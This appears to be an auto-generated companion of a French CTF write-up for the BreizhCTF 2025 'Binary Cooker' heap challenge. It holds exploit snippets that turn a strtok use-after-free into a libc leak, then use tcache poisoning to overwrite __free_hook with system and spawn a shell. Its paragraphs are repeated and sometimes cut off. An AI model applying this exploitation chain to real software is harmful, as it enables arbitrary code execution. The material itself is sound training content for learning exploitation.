# pwn - Binary Cooker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-24C87C4495D08786`
> Repository: BreizhCTF/breizhctf-2025
> Original path: pwn/binary-cooker/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/binary-cooker/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Lorsque le premier argument de strtok est NULL, la fonction continue d'extraire des tokens de la précédente chaine de caractères. Voici la documentation de strtok : DESCRIPTION The strtok() function breaks a string into a sequence of zero or more nonempty tokens. On the first call to strtok(), the string to be parsed should be specified in str. In each subsequent call that should parse the same string, str must be NULL. strtok stocke donc en interne un pointeur vers le prochain token. Le but du challenge est d'exploiter ce comportement pour obtenir un shell.

## Concept

Lorsque le premier argument de strtok est NULL, la fonction continue d'extraire des tokens de la précédente chaine de caractères. Voici la documentation de strtok : DESCRIPTION The strtok() function breaks a string into a sequence of zero or more nonempty tokens. On the first call to strtok(), the string to be parsed should be specified in str. In each subsequent call that should parse the same string, str must be NULL. strtok stocke donc en interne un pointeur vers le prochain token. Le but du challenge est d'exploiter ce comportement pour obtenir un shell.

## Objective

Reproduce the documented solution for pwn - Binary Cooker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnérabilité
- Leak libc
- Leak libc (command 2)
- Leak libc (command 3)

## Phases

### analysis: Vulnérabilité

En exploitant le comportement précédent il est possible d'obtenir un use-after-free avec les appels suivants : Dans le contexte du challenge, ce schéma peut être obtenu de la manière suivante : Nouvelle session i -> "abc,def" Split (s) : strtok(s->buf, delim) Reset de la session (r) : free(s->buf) Next token (n) : strtok(NULL, delim) En effet, le reset de la session libère toutes les chaines de caractères présentes dans la session, et il est possible d'appeler strtok(NULL, DELIM) via next_token.

```c
char *s = strdup("abc,def");
strtok(s, ",");
free(s);
strtok(NULL, ","); // UAF
```

### analysis: Leak libc

Voici les étapes pour obtenir un leak de la libc : 1. Allouer 7 buffers et faire pointer le pointeur interne de strtok (olds) dans le chunk #7. 2. Reset la session pour free tous les chunks. 3. Allouer des chunks de sorte que le prochain reset de session créé un chunk dans l'unsorted bin à l'emplacement du buffer #7. 4. Reset la session. Le chunk de l'unsorted bin contient maintenant des pointeurs vers la libc. Trigger la vulnérabilité pour obtenir un leak.

```py
# alloc 7 buffers (#1 - #7)
cmd("i", (b"A" * 7 + b",").ljust(BUF_SIZE, b"A"))
for _ in range(6):
    cmd("p")

# set the current buffer as buffer #7
cmd("P")
# set the strtok's internal pointer (olds) in buffer #7
cmd("s")
```

### analysis: Leak libc (command 2)

Voici les étapes pour obtenir un leak de la libc : 1. Allouer 7 buffers et faire pointer le pointeur interne de strtok (olds) dans le chunk #7. 2. Reset la session pour free tous les chunks. 3. Allouer des chunks de sorte que le prochain reset de session créé un chunk dans l'unsorted bin à l'emplacement du buffer #7. 4. Reset la session. Le chunk de l'unsorted bin contient maintenant des pointeurs vers la libc. Trigger la vulnérabilité pour obtenir un leak.

```py
# free all the chunks
# all the buffers end up in tcache, and the session is put in unsorted bin (as
# tcache 0xa0 has been filled by the buffers)
cmd("r")
```

### analysis: Leak libc (command 3)

Voici les étapes pour obtenir un leak de la libc : 1. Allouer 7 buffers et faire pointer le pointeur interne de strtok (olds) dans le chunk #7. 2. Reset la session pour free tous les chunks. 3. Allouer des chunks de sorte que le prochain reset de session créé un chunk dans l'unsorted bin à l'emplacement du buffer #7. 4. Reset la session. Le chunk de l'unsorted bin contient maintenant des pointeurs vers la libc. Trigger la vulnérabilité pour obtenir un leak.

```py
# consume the unsorted chunk
cmd("i", b"B" * 0x37)
cmd("p")

# alloc a new chunk after the new session to avoid it being consolidated with the top chunk
cmd("p")

# fill the 0xa0 tcache
cmd("i", b"B" * BUF_SIZE)
for _ in range(6):
    cmd("p")
```

### exploitation: Shell

L'obtention d'une primitive d'écriture arbitraire se fait via un tcache poisoning. Il faut dans un premier temps obtenir un use-after-free sur une structure de session puis modifier s->stack_idx afin de pouvoir modifier la liste chainée d'un tcache. 1. Allouer 4 chunks de taille 0x20, ce seront les chunks cibles pour le tcache poisoning. Allouer 7 chunks de taille 0xa0 et faire pointer olds sur le dernier chunk de 0xa0. Ces chunks vont remplir le tcache de taille 0xa0 et l'ancienne session va to

```py
# alloc some 0x20 chunks
r.sendlineafter(b"initial buffer: ", b"A")
for _ in range(3):
    cmd("p")

# alloc 7 chunks of size 0xa0 to fill tcache
# when free'd, the first session will ends up unsorted
# so the next session will be allocated from the tcache bin
cmd("i", (b"B" * 0x8F + b",").ljust(BUF_SIZE, b"B"))
for _ in range(6):
    cmd("p")

cmd("P")
cmd("s")
```

### exploitation: Shell (command 2)

L'obtention d'une primitive d'écriture arbitraire se fait via un tcache poisoning. Il faut dans un premier temps obtenir un use-after-free sur une structure de session puis modifier s->stack_idx afin de pouvoir modifier la liste chainée d'un tcache. 1. Allouer 4 chunks de taille 0x20, ce seront les chunks cibles pour le tcache poisoning. Allouer 7 chunks de taille 0xa0 et faire pointer olds sur le dernier chunk de 0xa0. Ces chunks vont remplir le tcache de taille 0xa0 et l'ancienne session va to

```py
cmd("r")
```

### exploitation: Shell (command 3)

L'obtention d'une primitive d'écriture arbitraire se fait via un tcache poisoning. Il faut dans un premier temps obtenir un use-after-free sur une structure de session puis modifier s->stack_idx afin de pouvoir modifier la liste chainée d'un tcache. 1. Allouer 4 chunks de taille 0x20, ce seront les chunks cibles pour le tcache poisoning. Allouer 7 chunks de taille 0xa0 et faire pointer olds sur le dernier chunk de 0xa0. Ces chunks vont remplir le tcache de taille 0xa0 et l'ancienne session va to

```py
# trigger the vuln
cmd("n")
# we now have s->buf = &s->stack_idx

# update stack_idx
# corrupt tcache 0x20 linked-list
cmd("i", p64(-126, sign="signed") + b"\x01")

cmd("P")

target = libc.sym["__free_hook"] - 8
cmd("i", p64(target))

# overwrite __free_hook
cmd("r")
cmd("i", b"/bin/sh;" + p64(libc.sym["system"]))
cmd("p")
cmd("p")
r.sendlineafter(b"\n> ", b"r")

r.sendline(b"cat flag.txt")
```

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `pwn/binary-cooker/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/binary-cooker/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
